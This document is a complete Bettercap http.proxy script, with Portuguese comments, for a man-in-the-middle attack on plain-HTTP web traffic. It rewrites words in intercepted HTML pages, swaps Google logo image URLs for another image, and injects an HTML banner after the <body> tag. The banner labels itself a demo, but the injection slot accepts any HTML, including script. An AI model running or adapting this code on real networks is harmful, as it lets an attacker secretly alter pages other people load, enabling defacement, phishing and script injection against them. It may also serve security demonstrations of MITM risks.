// ============================================================
// replace.js - script do http.proxy do Bettercap
// Intercepta respostas HTML em HTTP e altera texto/imagens.
// Interpretador JS do Bettercap é ES5: evite let/const/arrow.
// ============================================================

// ---- CONFIGURE AQUI o que quer substituir ----
// Cada item: { from: /regex/g, to: "novo texto" }
var TEXT_REPLACEMENTS = [
    { from: /Google/gi,   to: "Bettercap" },
    { from: /YouTube/gi,  to: "BcapTube" }
];

// Substitui URLs de imagens por outra URL.
// Use regex global (g) para trocar todas as ocorrencias.
var IMAGE_REPLACEMENTS = [
    {
        from: /https?:\/\/www\.google\.com\/images\/branding\/googlelogo\/[^"' ]+/g,
        to:   "https://i.imgur.com/your-new-image.png"
    }
];

// HTML injetado logo apos <body>. Pode ser vazio "" para desativar.
var INJECT_HTML = '<div style="background:#c00;color:#fff;text-align:center;padding:8px;font-size:15px;position:relative;z-index:9999;">Pagina modificada por MITM (demo)</div>';

// Flags (true = ativo)
var ENABLE_TEXT_REPLACEMENT   = true;
var ENABLE_IMAGE_REPLACEMENT  = true;
var ENABLE_HTML_INJECT        = true;
// ------------------------------------------------

function onResponse(req, res) {
    // So mexe em HTML
    if (!res.ContentType || res.ContentType.indexOf('text/html') !== 0) {
        return;
    }

    var body;
    try {
        body = res.ReadBody();
    } catch (e) {
        return;
    }
    if (!body) return;

    if (ENABLE_TEXT_REPLACEMENT) {
        for (var i = 0; i < TEXT_REPLACEMENTS.length; i++) {
            body = body.replace(TEXT_REPLACEMENTS[i].from, TEXT_REPLACEMENTS[i].to);
        }
    }

    if (ENABLE_IMAGE_REPLACEMENT) {
        for (var j = 0; j < IMAGE_REPLACEMENTS.length; j++) {
            body = body.replace(IMAGE_REPLACEMENTS[j].from, IMAGE_REPLACEMENTS[j].to);
        }
    }

    if (ENABLE_HTML_INJECT && INJECT_HTML) {
        body = body.replace(/<body([^>]*)>/i, '<body$1>' + INJECT_HTML);
    }

    res.Body = body;
}
